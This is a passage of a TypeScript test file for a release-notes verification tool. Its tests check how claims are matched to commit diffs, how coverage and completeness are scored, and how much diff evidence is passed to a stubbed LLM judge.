  assert.match(outside.reasoning, /5\.0\.3/, "the origin the note names is quoted");
  assert.match(outside.reasoning, /neither held nor passed through/);

  // The honest majority spelling: one line per hop of a move the release
  // aggregated. Named, never penalised — 26 of the corpus's 76 joinable
  // from-versions look like this.
  const [hop] = await verifyClaims(data as never, [claim(BUMP_TEXT, [9668])], {
    ...opts,
    bumps: bumpAnchor("confirmed", claimed, { from: "4.3.0", to: "5.0.4" }, "later-hop"),
  });
  assert.equal(hop.verdict, "verified");
  assert.equal(hop.confidence, exact.confidence);
  assert.match(hop.reasoning, /one hop of the wider move/);
});

test("an unresolved bump claim still takes the ordinary route", async () => {
  // No pin of that name moved: nothing was settled, so the claim is judged
  // like any other. The anchor stage must not swallow the whole class.
  let asked = 0;
  const engine: JudgeEngine = {
    name: "counting",
    async judge(): Promise<string> {
      asked++;
      return '{"verdict":"verified","confidence":0.8,"files":[],"reasoning":"the diff carries it"}';
    },
  };
  const data = releaseData([{ path: "src/a.ts", patch: "@@ -1 +1 @@\n-a\n+b\n" }]);
  const [only] = await verifyClaims(data as never, [claim(BUMP_TEXT, [9668])], {
    judgeMode: "auto",
    engine,
    concurrency: 1,
    maxHunks: 4,
    maxEvidenceChars: 4000,
    bumps: new Map(),
  });
  assert.equal(asked, 1, "the claim was put to the judge like any other");
  assert.equal(only.verdict, "verified");
  assert.equal(only.judged, true);
});

test("a commit whose diff cannot be read is recorded, not counted as empty", async () => {
  // The difference decides a score. An unfetchable commit used to come back
  // as an empty file list, which is indistinguishable from a commit that
  // changed nothing — and a commit that changed nothing contributes no churn,
  // so it leaves the coverage ratio's denominator. Measured on the real thing
  // 2026-08-06: 14 commit diffs lost to a GitHub rate limit took
  // GyulyVGC/sniffnet@v1.5.1 from completeness 1 to 100. Reading less made
  // the release look better documented.
  const readable: Commit = {
    sha: "aaaa111122", subject: "Add the loader", body: "", author: "dev", prNumbers: [],
  };
  const unreadable: Commit = {
    sha: "bbbb333344", subject: "Touch everything", body: "", author: "dev", prNumbers: [],
  };
  const file = {
    path: "src/loader.js", status: "modified", additions: 40, deletions: 2,
    patch: "@@ -1,2 +1,42 @@\n+class PluginLoader {\n+  const lazy = () => import(modulePath);\n+}\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [readable, unreadable], files: [file],
    commitFiles: async (sha: string) => {
      if (sha === unreadable.sha) throw new Error("gh: API rate limit exceeded");
      return [file];
    },
    warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };
  const cl = claim("Add the `PluginLoader` that lazy-loads via `modulePath`");
  cl.codeSpans = ["PluginLoader", "modulePath"];
  const results = await verifyClaims(data, [cl], opts);
  const coverage = await computeCoverage(data, [cl], results);

  assert.deepEqual([...coverage.unreadableShas], [unreadable.sha]);
  assert.ok(
    coverage.uncovered.some((u) => u.commit.sha === unreadable.sha),
    "it is still reported as undocumented — unknown is not documented",
  );
});

test("an unreadable commit makes completeness unknown, never better", async () => {
  const { computeMetrics } = await import("../src/metrics.ts");
  const commits: Commit[] = [
    { sha: "aaaa111122", subject: "Add the loader", body: "", author: "dev", prNumbers: [] },
    { sha: "bbbb333344", subject: "Touch everything", body: "", author: "dev", prNumbers: [] },
  ];
  const file = {
    path: "src/loader.js", status: "modified", additions: 40, deletions: 2,
    patch: "@@ -1,2 +1,42 @@\n+class PluginLoader {\n+  const lazy = () => import(modulePath);\n+}\n",
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };
  const cl = () => {
    const c = claim("Add the `PluginLoader` that lazy-loads via `modulePath`");
    c.codeSpans = ["PluginLoader", "modulePath"];
    return c;
  };

  const make = async (failing: string | null) => {
    const data = {
      repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
      commits, files: [file],
      commitFiles: async (sha: string) => {
        if (sha === failing) throw new Error("gh: API rate limit exceeded");
        return [file];
      },
      warnings: [] as string[],
    };
    const c = cl();
    const results = await verifyClaims(data, [c], opts);
    const coverage = await computeCoverage(data, [c], results);
    const context = { languages: null, codeBytes: null, releaseCadenceDays: null };
    return computeMetrics({ data, results, coverage, context });
  };

  const whole = await make(null);
  const partial = await make("bbbb333344");
  assert.equal(typeof whole.scores.completeness, "number", "a fully read release is measured");
  assert.equal(
    partial.scores.completeness,
    null,
    "a release the tool could not fully read reports completeness as unknown",
  );
  assert.equal(partial.churnCoveredRatio, null);
});

test("a bump claim documents the commit that moves its pin — and only that one", async () => {
  // The evidence of a bump claim is go.mod and go.sum: not because the claim
  // describes those files, but because that is where the version line sits.
  // Pooled into the file-majority union it used to cover any commit that
  // happened to touch a manifest — opencloud@v7.1.0 kept a test fix
  // documented off a claim about `golang.org/x/text`, and hiding that claim's
  // notes changed nothing, which is what `pnpm mutate-notes` measured as a
  // missed `omission`. Bump claims now leave that route and take the one that
  // fits them: the pin they name.
  const goMod = (from: string, to: string) => ({
    path: "go.mod",
    status: "modified",
    additions: 1,
    deletions: 1,
    patch: `@@ -1,3 +1,3 @@\n-\t${from}\n+\t${to}\n`,
  });
  const ownBump: Commit = {
    sha: "aaaa111122", subject: "bump the pin the note names", body: "", author: "dev", prNumbers: [],
  };
  const otherBump: Commit = {
    sha: "bbbb333344", subject: "a test fix that also moves a different pin", body: "", author: "dev", prNumbers: [],
  };
  const filesFor = new Map([
    [ownBump.sha, [goMod("golang.org/x/text v0.36.0", "golang.org/x/text v0.37.0")]],
    [otherBump.sha, [goMod("example.com/reva/v2 v2.46.1", "example.com/reva/v2 v2.46.2")]],
  ]);
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [ownBump, otherBump],
    files: [goMod("golang.org/x/text v0.36.0", "golang.org/x/text v0.37.0")],
    commitFiles: async (sha: string) => filesFor.get(sha) ?? [],
    warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };
  const cl = claim("build(deps): bump golang.org/x/text from 0.36.0 to 0.37.0");
  cl.bump = { name: "golang.org/x/text", from: "0.36.0", to: "0.37.0" };
  const results = await verifyClaims(data, [cl], opts);
  const coverage = await computeCoverage(data, [cl], results);

  const uncovered = new Set(coverage.uncovered.map((u) => u.commit.sha));
  assert.equal(uncovered.has(ownBump.sha), false, "the commit moving the claimed pin is documented");
  assert.equal(
    uncovered.has(otherBump.sha),
    true,
    "a commit moving some other pin is not documented by this claim",
  );
});

// The pool a judge would read is the publisher quoting itself. 1297 of 1298
// claims in anthropics/claude-code releases whose diff is CHANGELOG.md plus
// feed.xml came back `no-evidence` after one model call each.
function notesFile(path: string): { path: string; status: string; additions: number; deletions: number; patch: string } {
  return { path, status: "modified", additions: 1, deletions: 0, patch: "@@ -1,1 +1,2 @@\n # Notes\n+- Add the frobnicate command" };
}

function prefilterRelease(files: ReturnType<typeof notesFile>[], extra: { truncated?: boolean } = {}) {
  return {
    repoLabel: "t/t",
    baseRef: "v1",
    headRef: "v2",
    notes: "",
    commits: [] as Commit[],
    files,
    commitFiles: async () => files,
    warnings: [] as string[],
    ...extra,
  };
}

const PREFILTER_OPTS = { concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };

function countingEngine(answer: string): { engine: JudgeEngine; calls: () => number } {
  let n = 0;
  return {
    engine: { name: "count", judge: async () => (n++, answer) },
    calls: () => n,
  };
}

test("prefilter: a claim whose whole diff is CHANGELOG.md and feed.xml gets no-evidence without a judge call", async () => {
  const { engine, calls } = countingEngine(
    '{"verdict":"verified","confidence":0.9,"files":["CHANGELOG.md"],"reasoning":"the changelog says so"}',
  );
  const data = prefilterRelease([notesFile("CHANGELOG.md"), notesFile("feed.xml")]);
  const claims = [claim("Add the frobnicate command"), { ...claim("Fix the widget"), id: 1 }];
  for (const judgeMode of ["auto", "all"] as const) {
    const results = await verifyClaims(data, claims, { ...PREFILTER_OPTS, judgeMode, engine, escalateEngine: null });
    assert.deepEqual(results.map((r) => r.verdict), ["no-evidence", "no-evidence"], judgeMode);
    assert.ok(results.every((r) => r.judged === false && !r.judgeFailed));
  }
  assert.equal(calls(), 0, "the judge was asked about notes quoting themselves");
});

test("prefilter: one file that is not a notes carrier puts the judge back in charge", async () => {
  const { engine, calls } = countingEngine('{"verdict":"no_evidence","confidence":0.8,"files":[],"reasoning":"r"}');
  const code = { ...notesFile("src/frobnicate.ts"), patch: "@@ -1,1 +1,2 @@\n export {};\n+export const frobnicate = 1;" };
  const data = prefilterRelease([notesFile("CHANGELOG.md"), notesFile("feed.xml"), code]);
  await verifyClaims(data, [claim("Add the frobnicate command")], { ...PREFILTER_OPTS, judgeMode: "auto", engine, escalateEngine: null });
  assert.ok(calls() > 0);
});

test("prefilter: an unreadable or truncated diff is not 'nothing but notes'", async () => {
  const { engine, calls } = countingEngine('{"verdict":"no_evidence","confidence":0.8,"files":[],"reasoning":"r"}');
  const opts = { ...PREFILTER_OPTS, judgeMode: "auto" as const, engine, escalateEngine: null };
  await verifyClaims(prefilterRelease([]), [claim("Add the frobnicate command")], opts);
  const afterEmpty = calls();
  assert.ok(afterEmpty > 0, "an empty pool (a lost diff) must still reach the judge");
  await verifyClaims(prefilterRelease([notesFile("CHANGELOG.md")], { truncated: true }), [claim("Add the frobnicate command")], opts);
  assert.ok(calls() > afterEmpty, "a truncated diff hides files; the judge must still read it");
});

test("prefilter: --judge off is untouched, and a deterministic verified is never lowered", async () => {
  const data = prefilterRelease([notesFile("CHANGELOG.md"), notesFile("feed.xml")]);
  const off = await verifyClaims(data, [claim("Add the frobnicate command")], {
    ...PREFILTER_OPTS, judgeMode: "off", engine: null, escalateEngine: null,
  });
  // The prefilter lives on the judge path only: without a judge the verdict is
  // the one the deterministic route always gave.
  const { engine } = countingEngine("{}");
  const on = await verifyClaims(data, [claim("Add the frobnicate command")], {
    ...PREFILTER_OPTS, judgeMode: "auto", engine, escalateEngine: null,
  });
  assert.equal(off[0].verdict, "no-evidence");
  assert.equal(off[0].reasoning.includes("carries the release notes"), false);
  assert.notEqual(on[0].verdict, "verified");
  assert.ok(on[0].reasoning.includes("carries the release notes"));

  // A generated entry is true by construction; the prefilter only ever takes a
  // claim down to no-evidence from a verdict that was not already settled.
  const pr = { ...claim("Add the frobnicate command by @x in #7", [7]) };
  const linked: Commit = { sha: "abc123def", subject: "Add the frobnicate command (#7)", body: "", author: "dev", prNumbers: [7] };
  const anchored = { ...data, commits: [linked] };
  const kept = await verifyClaims(anchored, [pr], {
    ...PREFILTER_OPTS, judgeMode: "all", engine, escalateEngine: null,
  });
  assert.equal(kept[0].verdict, "verified");
  assert.equal(kept[0].generated, true);
});

// ---------- a judged bump claim the range diff explains (forge issue #26) ----------

test("a judged `contradicted` on a version the package passed through is partial; a real miss stays contradicted", async () => {
  // opencloud-eu/web v8.2.0: "update pnpm to v11.28.5" against a diff that
  // writes pnpm@11.28.4 → pnpm@11.28.8. The notes list every hop, the range
  // diff shows the end state. The judge calls that a contradiction and the
  // release is capped at 35; nobody wrote anything false.
  let calls = 0;
  const engine: JudgeEngine = {
    name: "stub",
    async judge() {
      calls++;
      return '{"verdict":"contradicted","confidence":0.9,"files":["package.json"],"reasoning":"the diff names another version"}';
    },
  };
  const opts = { judgeMode: "all" as const, engine, concurrency: 1, maxHunks: 4, maxEvidenceChars: 4000 };
  const data = releaseData([
    {
      path: "package.json",
      patch: '@@ -80,3 +80,3 @@\n-  "packageManager": "pnpm@11.28.4",\n+  "packageManager": "pnpm@11.28.8",\n',
    },
  ]);
  const text = "chore(deps): update pnpm to v11.28.5 (#3571)";
  const bumped = (to: string) => ({ ...claim(text.replace("11.28.5", to), [3571]), bump: { name: "pnpm", to: `v${to}` } });

  const [hop] = await verifyClaims(data as never, [bumped("11.28.5")], opts);
  assert.equal(hop.verdict, "partial");
  assert.equal(hop.judged, true);
  assert.match(hop.reasoning, /11\.28\.4 → 11\.28\.8/);
  assert.equal(calls, 1, "no second look: the verdict it exists to double-check is gone");

  // The package never gets near the claimed version: still a contradiction.
  const [miss] = await verifyClaims(data as never, [bumped("12.0.0")], opts);
  assert.equal(miss.verdict, "contradicted");

  // And without a bump claim the judge's word stands untouched.
  const [plain] = await verifyClaims(data as never, [claim(text, [3571])], opts);
  assert.equal(plain.verdict, "contradicted");
});

// ---------- decision points the mutation harness found unwatched ----------

function recordingEngine(answer: string): { engine: JudgeEngine; prompts: string[] } {
  const prompts: string[] = [];
  return {
    engine: { name: "rec", judge: async (prompt: string) => (prompts.push(prompt), answer) },
    prompts,
  };
}

const REC_OPTS = { concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };

test("a verified under a security heading gets its second look without any advisory id", async () => {
  const verified = '{"verdict":"verified","confidence":0.9,"files":[],"reasoning":"ok"}';
  const data = releaseData([{ path: "src/a.ts", patch: "@@ -1,1 +1,2 @@\n x\n+y\n" }]);
  const calls = async (section: string): Promise<number> => {
    const { engine, prompts } = recordingEngine(verified);
    const c = { ...claim("Tightened the zebra handling"), section };
    await verifyClaims(data, [c], { ...REC_OPTS, judgeMode: "all", engine, escalateEngine: null });
    return prompts.length;
  };
  assert.equal(await calls("Security fixes"), 3, "a security section is reviewed twice more");
  assert.equal(await calls("What's Changed"), 1, "the same verdict elsewhere is one call");
});

test("the judge is shown related commits only when they share real overlap, and at most three", async () => {
  const mk = (n: number, subject: string): Commit => ({
    sha: String(n).repeat(40), subject, body: "", author: "dev", prNumbers: [],
  });
  const data = {
    ...releaseData([{ path: "src/a.ts", patch: "@@ -1,1 +1,2 @@\n x\n+y\n" }]),
    commits: [
      mk(2, "alpha bravo charlie uno"),
      mk(3, "alpha bravo charlie dos"),
      mk(4, "alpha bravo charlie tres"),
      mk(5, "alpha bravo charlie cuatro"),
    ],
  };
  const { engine, prompts } = recordingEngine('{"verdict":"no_evidence","confidence":0.5,"files":[],"reasoning":"r"}');
  await verifyClaims(data, [claim("Rework alpha bravo charlie delta echo")], {
    ...REC_OPTS, judgeMode: "all", engine, escalateEngine: null,
  });
  const linked = prompts[0].split("Linked commits:")[1] ?? "";
  assert.ok(linked.includes("alpha bravo charlie uno"), "real overlap is shown");
  assert.ok(!linked.includes("cuatro"), "the fourth related commit is cut");

  // One shared word out of five is similarity 0.2 — a coincidence. Alone, so
  // the cap above cannot be what hides it.
  const sliver = {
    ...data,
    commits: [mk(1, "Rework golf hotel india juliet"), mk(2, "alpha bravo charlie uno")],
  };
  const second = recordingEngine('{"verdict":"no_evidence","confidence":0.5,"files":[],"reasoning":"r"}');
  await verifyClaims(sliver, [claim("Rework alpha bravo charlie delta echo")], {
    ...REC_OPTS, judgeMode: "all", engine: second.engine, escalateEngine: null,
  });
  const shown = second.prompts[0].split("Linked commits:")[1] ?? "";
  assert.ok(shown.includes("alpha bravo charlie uno"));
  assert.ok(!shown.includes("golf hotel"), "a sliver of overlap is no related commit");
});

test("capHunks stops at a budget spent exactly instead of appending an empty hunk", () => {
  const out = capHunks([{ path: "a", hunk: "x".repeat(10) }, { path: "b", hunk: "y".repeat(5) }], 10);
  assert.deepEqual(out.map((h) => h.path), ["a"]);
});

test("a claim with exactly one content token is vague", () => {
  assert.equal(isVagueClaim(claim("Frobnicate")), true);
});

test("a range of nothing but merge commits keeps them countable; a mixed one hides only the merges", () => {
  const mk = (n: string, subject: string): Commit => ({ sha: n.repeat(40), subject, body: "", author: "d", prNumbers: [] });
  const merges = [mk("a", "Merge pull request #1 from x/y"), mk("b", "Merge branch 'main'")];
  assert.deepEqual([...mergeCommitShas(merges)], []);
  assert.deepEqual([...mergeCommitShas([...merges, mk("c", "Fix the thing")])], [merges[0].sha, merges[1].sha]);
});

function coverageFixture(commits: Commit[], filesBySha: Record<string, DiffFileLike[]>) {
  return {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits,
    files: Object.values(filesBySha).flat(),
    commitFiles: async (sha: string) => filesBySha[sha] ?? [],
    warnings: [] as string[],
  };
}
type DiffFileLike = { path: string; status: string; additions: number; deletions: number; patch: string };

function settled(c: Claim, verdict: ClaimResult["verdict"], commitShas: string[], files: string[]): ClaimResult {
  return {
    claim: c, verdict, confidence: 0.9, reasoning: "",
    evidence: { commitShas, files, matchedTerms: [], methods: [] },
    judged: false, generated: false,
  };
}

const COV_A: Commit = { sha: "a".repeat(40), subject: "Alpha work", body: "", author: "d", prNumbers: [] };
const COV_B: Commit = { sha: "b".repeat(40), subject: "Beta work", body: "", author: "d", prNumbers: [] };
const COV_FILE = (path: string, patch: string, additions = 3): DiffFileLike =>
  ({ path, status: "modified", additions, deletions: 0, patch });

test("a commit whose diff came back empty is not documented by a claim that cites files elsewhere", async () => {
  // `[].every(...)` is true: without the explicit length guard an anchored
  // claim's evidence "cites every file" of a commit that has none.
  const a = COV_FILE("src/a.ts", "@@ -1 +1 @@\n+nothing relevant\n");
  const data = coverageFixture([COV_A, COV_B], { [COV_A.sha]: [a], [COV_B.sha]: [] });
  const c = claim("Reworked the zebra");
  const coverage = await computeCoverage(data, [c], [settled(c, "verified", [COV_A.sha], ["src/a.ts"])]);
  assert.deepEqual(coverage.uncovered.map((u) => u.commit.sha), [COV_B.sha]);
});

test("only a verified or partial verdict lends its evidence commits to coverage", async () => {
  const f = COV_FILE("src/a.ts", "@@ -1 +1 @@\n+nothing relevant\n");
  const data = coverageFixture([COV_A], { [COV_A.sha]: [f] });
  const c = claim("Reworked the zebra");
  const uncoveredFor = async (verdict: ClaimResult["verdict"]) =>
    (await computeCoverage(data, [c], [settled(c, verdict, [COV_A.sha], [])])).uncovered.length;
  assert.equal(await uncoveredFor("no-evidence"), 1);
  assert.equal(await uncoveredFor("contradicted"), 1);
  assert.equal(await uncoveredFor("verified"), 0);
  assert.equal(await uncoveredFor("partial"), 0);
});

test("a carried-over line that was judged (not skipped) still documents the commit it names", async () => {
  const f = COV_FILE("src/a.ts", "@@ -1 +1 @@\n+nothing relevant\n");
  const data = coverageFixture([COV_A], { [COV_A.sha]: [] });
  const c = { ...claim("Reworked the zebra"), shas: [COV_A.sha.slice(0, 8)], carriedOverFrom: "v1" };
  const judged = (await computeCoverage(data, [c], [settled(c, "no-evidence", [], [])])).uncovered.length;
  const skippedToo = (await computeCoverage(data, [c], [settled(c, "skipped", [], [])])).uncovered.length;
  assert.equal(judged, 0, "it anchors a commit in this range, so it is an assertion about this release");
  assert.equal(skippedToo, 1, "standing text that was skipped documents nothing");
  void f;
});

test("the uncovered list leads with the biggest silent commit", async () => {
  const small = COV_FILE("src/a.ts", "@@ -1 +1 @@\n+x\n", 2);
  const big = COV_FILE("src/b.ts", "@@ -1 +1 @@\n+y\n", 90);
  const data = coverageFixture([COV_A, COV_B], { [COV_A.sha]: [small], [COV_B.sha]: [big] });
  const coverage = await computeCoverage(data, [], []);
  assert.deepEqual(coverage.uncovered.map((u) => u.commit.sha), [COV_B.sha, COV_A.sha]);
});

test("an unanchored claim whose one prose identifier is in the diff is partial, not no-evidence", async () => {
  const data = releaseData([{ path: "src/a.ts", patch: "@@ -1,1 +1,2 @@\n x\n+call some_ident()\n" }]);
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };
  const [one] = await verifyClaims(data, [claim("Rework some_ident handling")], opts);
  assert.equal(one.verdict, "partial");
  const [none] = await verifyClaims(data, [claim("Rework other_ident handling")], opts);
  assert.equal(none.verdict, "no-evidence");
});

// ROADMAP entry 2 (closed 2026-12-01), measured 2026-10-05: zed v1.13.2's note for PR #62063
// anchors one commit of twelve hunks in four files, 9,582 characters, and the
// top six hunks it was judged on dropped the regression test and the caller
// that wraps `MultiBufferRow`. This is that shape: twelve hunks, one of which
// shares no token with the note, under the 20,000-character budget.
const TAB_CLAIM = claim("Fixed a panic when selections are added by tab-expanded column (#62063)", [62063]);
const TAB_COMMIT: Commit = {
  sha: "eb4ae4b155f61e50c2fe6d441a18f6a8d0b59041",
  subject: "editor: Fix panic in tab-expanded column selections (#62063)",
  body: "",
  author: "dev",
  prNumbers: [62063],
};
const TAB_UNSCORED = "@@ -12,3 +12,4 @@ use super::*;\n+use crate::test::fold_fixture;\n";
const TAB_FILES: DiffFileLike[] = (
  [
    ["crates/editor/src/display_map.rs", [
      "@@ -1547,7 +1547,7 @@ impl DisplaySnapshot {\n-        let row = buffer_row;\n+        let tab_row = tab_snapshot.buffer_row_to_tab_row(buffer_row);\n",
      "@@ -1555,15 +1555,21 @@ impl DisplaySnapshot {\n+        // a tab-expanded column is measured in tab-map rows\n+        let column = tab_row.expanded_column();\n",
    ]],
    ["crates/editor/src/display_map/tab_map.rs", [
      "@@ -392,6 +392,11 @@ impl TabSnapshot {\n+    pub fn buffer_row_to_tab_row(&self, row: MultiBufferRow) -> TabRow {\n+        TabRow(row.0)\n+    }\n",
      "@@ -410,3 +415,4 @@ impl TabSnapshot {\n+    pub fn expanded_column(&self) -> u32 { self.column }\n",
    ]],
    ["crates/editor/src/editor_tests.rs", [
      TAB_UNSCORED,
      "@@ -9120,6 +9120,40 @@ fn test_add_selection_above_below() {\n+fn test_add_selection_by_tab_expanded_column_does_not_panic() {\n+    // selections above and below a multi-line fold\n+}\n",
    ]],
    ["crates/editor/src/selections_collection.rs", [
      "@@ -405,7 +405,7 @@ impl SelectionsCollection {\n-        let row = start.row;\n+        let row = MultiBufferRow(start.row);\n",
      "@@ -444,31 +444,33 @@ impl SelectionsCollection {\n+            let columns = tab_snapshot.expanded_column(row);\n",
      "@@ -491,7 +493,7 @@ impl SelectionsCollection {\n+        self.add_selection(row, column);\n",
      "@@ -520,4 +522,4 @@ impl SelectionsCollection {\n-        rows.push(row);\n+        rows.push(MultiBufferRow(row));\n",
      "@@ -560,2 +562,2 @@ impl SelectionsCollection {\n+    // panic: row past the fold\n",
      "@@ -600,2 +602,2 @@ impl SelectionsCollection {\n+        selections.sort_by_key(|s| s.start);\n",
    ]],
  ] as Array<[string, string[]]>
).map(([path, hunks]) => ({ path, status: "modified", additions: hunks.length, deletions: 0, patch: hunks.join("") }));
const TAB_HUNKS = TAB_FILES.flatMap((f) => f.patch.split(/^(?=@@)/m).map((hunk) => ({ path: f.path, hunk })));
const TAB_CHARS = TAB_HUNKS.reduce((n, h) => n + h.hunk.length, 0);
// What the twelve hunks cost in the prompt: each also carries the `--- path`
// line and separator the judge prompt puts before it.
const TAB_FIT = TAB_HUNKS.reduce((n, h) => n + h.hunk.length + h.path.length + 7, 0);
const tabRelease = (commits: Commit[]) => ({
  repoLabel: "zed-industries/zed", baseRef: "v1.13.1", headRef: "v1.13.2", notes: "",
  commits, files: TAB_FILES, commitFiles: async () => TAB_FILES, warnings: [] as string[],
});
const WHOLE_HEAD = "Diff evidence (all of the linked commits' diff that could be loaded, changelog files left out — not a relevance selection):";
const RANKED_HEAD = "Candidate diff evidence (may be incomplete — it was pre-filtered by relevance):";
/** The judge prompts one claim produces against a stub that answers each in turn. */
async function tabPrompts(data: Parameters<typeof verifyClaims>[0], cl: Claim, maxEvidenceChars: number, answers: string[]) {
  const prompts: string[] = [];
  await verifyClaims(data, [cl], {
    judgeMode: "all", concurrency: 1, maxHunks: 6, maxEvidenceChars, escalateEngine: null,
    engine: { name: "capture", judge: async (p: string) => {
      prompts.push(p);
      return answers[prompts.length - 1] ?? '{"verdict":"partial","confidence":0.5,"files":[],"reasoning":"r"}';
    } },
  });
  return prompts;
}
/** What the six-hunk cap hands over — the selection every route made before. */
const topSix = (cl: Claim, budget: number) =>
  capHunks(rankHunks(cl, TAB_FILES, 6), budget).map(({ path, hunk }) => ({ path, hunk }));

test("a small anchored commit reaches the judge whole, not cut to six hunks", async () => {
  // The shape holds: the cap drops scored hunks, and one hunk scores nothing.
  assert.equal(TAB_HUNKS.length, 12);
  assert.ok(TAB_CHARS < 20000);
  assert.ok(rankHunks(TAB_CLAIM, TAB_FILES, 99).length > 6, "the cap must cut scored hunks");
  assert.ok(!rankHunks(TAB_CLAIM, TAB_FILES, 99).some((h) => h.hunk === TAB_UNSCORED));

  const { hunks } = await claimEvidence(tabRelease([TAB_COMMIT]), TAB_CLAIM, { maxHunks: 6, maxEvidenceChars: 20000 });
  assert.equal(hunks.length, 12, "every hunk of the linked commit is evidence");
  assert.deepEqual(new Set(hunks.map((h) => h.path + h.hunk)), new Set(TAB_HUNKS.map((h) => h.path + h.hunk)));
  // The six the cap chose still lead, in the same order — a commit the cap
  // never cut builds the prompt it always built; the hunk nothing matched
  // closes the list.
  assert.deepEqual(hunks.slice(0, 6), topSix(TAB_CLAIM, 20000));
  assert.equal(hunks.at(-1)?.hunk, TAB_UNSCORED);

  // And it is what the judge is shown — the prompt a check sends and --estimate counts.
  const prompts: string[] = [];
  await verifyClaims(tabRelease([TAB_COMMIT]), [TAB_CLAIM], {
    judgeMode: "all", concurrency: 1, maxHunks: 6, maxEvidenceChars: 20000, escalateEngine: null,
    engine: { name: "capture", judge: async (p: string) => {
      prompts.push(p);
      return '{"verdict":"verified","confidence":0.9,"files":[],"reasoning":"r"}';
    } },
  });
  for (const h of TAB_HUNKS) assert.ok(prompts[0].includes(h.hunk), `judge never saw ${h.hunk.split("\n")[0]}`);
});

test("the prompt calls a whole anchored commit what it is, and a ranked selection pre-filtered", async () => {
  const [whole] = await tabPrompts(tabRelease([TAB_COMMIT]), TAB_CLAIM, 20000, []);
  assert.ok(whole.includes(WHOLE_HEAD) && !whole.includes(RANKED_HEAD), "a fitting anchored commit is not a relevance pick");
  const [over] = await tabPrompts(tabRelease([TAB_COMMIT]), TAB_CLAIM, TAB_FIT - 1, []);
  assert.ok(over.includes(RANKED_HEAD) && !over.includes(WHOLE_HEAD), "one character over, it is ranked again");
  const unanchored = claim("Fixed a panic when selections are added by tab-expanded column");
  const [release] = await tabPrompts(tabRelease([]), unanchored, 20000, []);
  assert.ok(release.includes(RANKED_HEAD) && !release.includes(WHOLE_HEAD), "an unanchored pool is always a pick");
});

test("after a need round the prompt is whole only while every hunk of the commit is still in it", async () => {
  // The requested file goes first and the budget cuts from the end: a small
  // one leaves the commit intact, one the size of the budget pushes it out.
  for (const [lines, head] of [[3, WHOLE_HEAD], [700, RANKED_HEAD]] as const) {
    const wanted = { path: "crates/editor/src/editor.rs", status: "modified", additions: lines, deletions: 0,
      patch: "@@ -1,1 +1,700 @@\n" + "+    // filler to take the evidence budget\n".repeat(lines) };
    const files = [...TAB_FILES, wanted];
    const data = { ...tabRelease([TAB_COMMIT]), files, commitFiles: async () => TAB_FILES };
    const prompts = await tabPrompts(data, TAB_CLAIM, 20000, ['{"need":["crates/editor/src/editor.rs"]}']);
    assert.equal(prompts.length, 2);
    assert.ok(prompts[0].includes(WHOLE_HEAD));
    assert.ok(prompts[1].includes("filler to take the evidence budget"), "the requested file was served");
    assert.ok(prompts[1].includes(head), `${lines} lines requested`);
  }
});

test("an anchored commit one character over the budget keeps the ranked six", async () => {
  const at = await claimEvidence(tabRelease([TAB_COMMIT]), TAB_CLAIM, { maxHunks: 6, maxEvidenceChars: TAB_FIT });
  assert.equal(at.hunks.length, 12, "a commit that fits the budget exactly is whole");
  // One under: the hunks alone still fit (TAB_CHARS), their headers do not —
  // and without a cap, a commit of many one-line hunks is mostly headers.
  assert.ok(TAB_CHARS < TAB_FIT - 1);
  const over = await claimEvidence(tabRelease([TAB_COMMIT]), TAB_CLAIM, { maxHunks: 6, maxEvidenceChars: TAB_FIT - 1 });
  assert.deepEqual(over.hunks, topSix(TAB_CLAIM, TAB_FIT - 1));
});

test("a changelog edit in the anchored commit does not count against the fit — it is never evidence", async () => {
  const changelog = {
    path: "CHANGELOG.md", status: "modified", additions: 260, deletions: 0,
    patch: "@@ -1,1 +1,261 @@\n" + "+- Fixed a panic when selections are added by tab-expanded column (#62063)\n".repeat(260),
  };
  assert.ok(TAB_FIT + changelog.patch.length > 20000, "counted, the changelog would push the commit over");
  const files = [...TAB_FILES, changelog];
  const data = { ...tabRelease([TAB_COMMIT]), files, commitFiles: async () => files };
  const { hunks } = await claimEvidence(data, TAB_CLAIM, { maxHunks: 6, maxEvidenceChars: 20000 });
  assert.equal(hunks.length, 12);
  assert.ok(!hunks.some((h) => h.path === "CHANGELOG.md"));
});

test("capAnchored keeps the six-hunk cap on a fitting anchored commit — the retrieval lab's baseline arm", async () => {
  const capped = await claimEvidence(tabRelease([TAB_COMMIT]), TAB_CLAIM, { maxHunks: 6, maxEvidenceChars: 20000, capAnchored: true });
  assert.deepEqual(capped.hunks, topSix(TAB_CLAIM, 20000));
  assert.equal(capped.whole, false);
});

test("an unanchored claim's pool is the release, and the six-hunk cap still picks from it", async () => {
  const unanchored = claim("Fixed a panic when selections are added by tab-expanded column");
  const { hunks } = await claimEvidence(tabRelease([]), unanchored, { maxHunks: 6, maxEvidenceChars: 20000 });
  assert.deepEqual(hunks, topSix(unanchored, 20000));
});

test("a vague note on a small commit gets every file of it, each whole, as the vague route sends them", async () => {
  // Nothing in the note matches the diff, so there is no ranking to lead
  // with: the route sends files rather than hunks, and a small commit sends
  // all of them. The first note has no rankable token at all; the second has
  // tokens, none of which the diff shares.
  const linked: Commit = { sha: "abc123def", subject: "Polish (#7)", body: "", author: "dev", prNumbers: [7] };
  const files = Array.from({ length: 7 }, (_, i) => ({
    path: `src/m${i}.ts`, status: "modified", additions: 1, deletions: 0,
    patch: `@@ -1,1 +1,2 @@\n+const k${i} = ${i};\n` + (i === 0 ? "@@ -9,1 +10,2 @@\n+const z = 0;\n" : ""),
  }));
  const data = { repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "", commits: [linked], files,
    commitFiles: async () => files, warnings: [] as string[] };
  for (const text of ["Updates and fixes (#7)", "Polished the onboarding flow (#7)"]) {
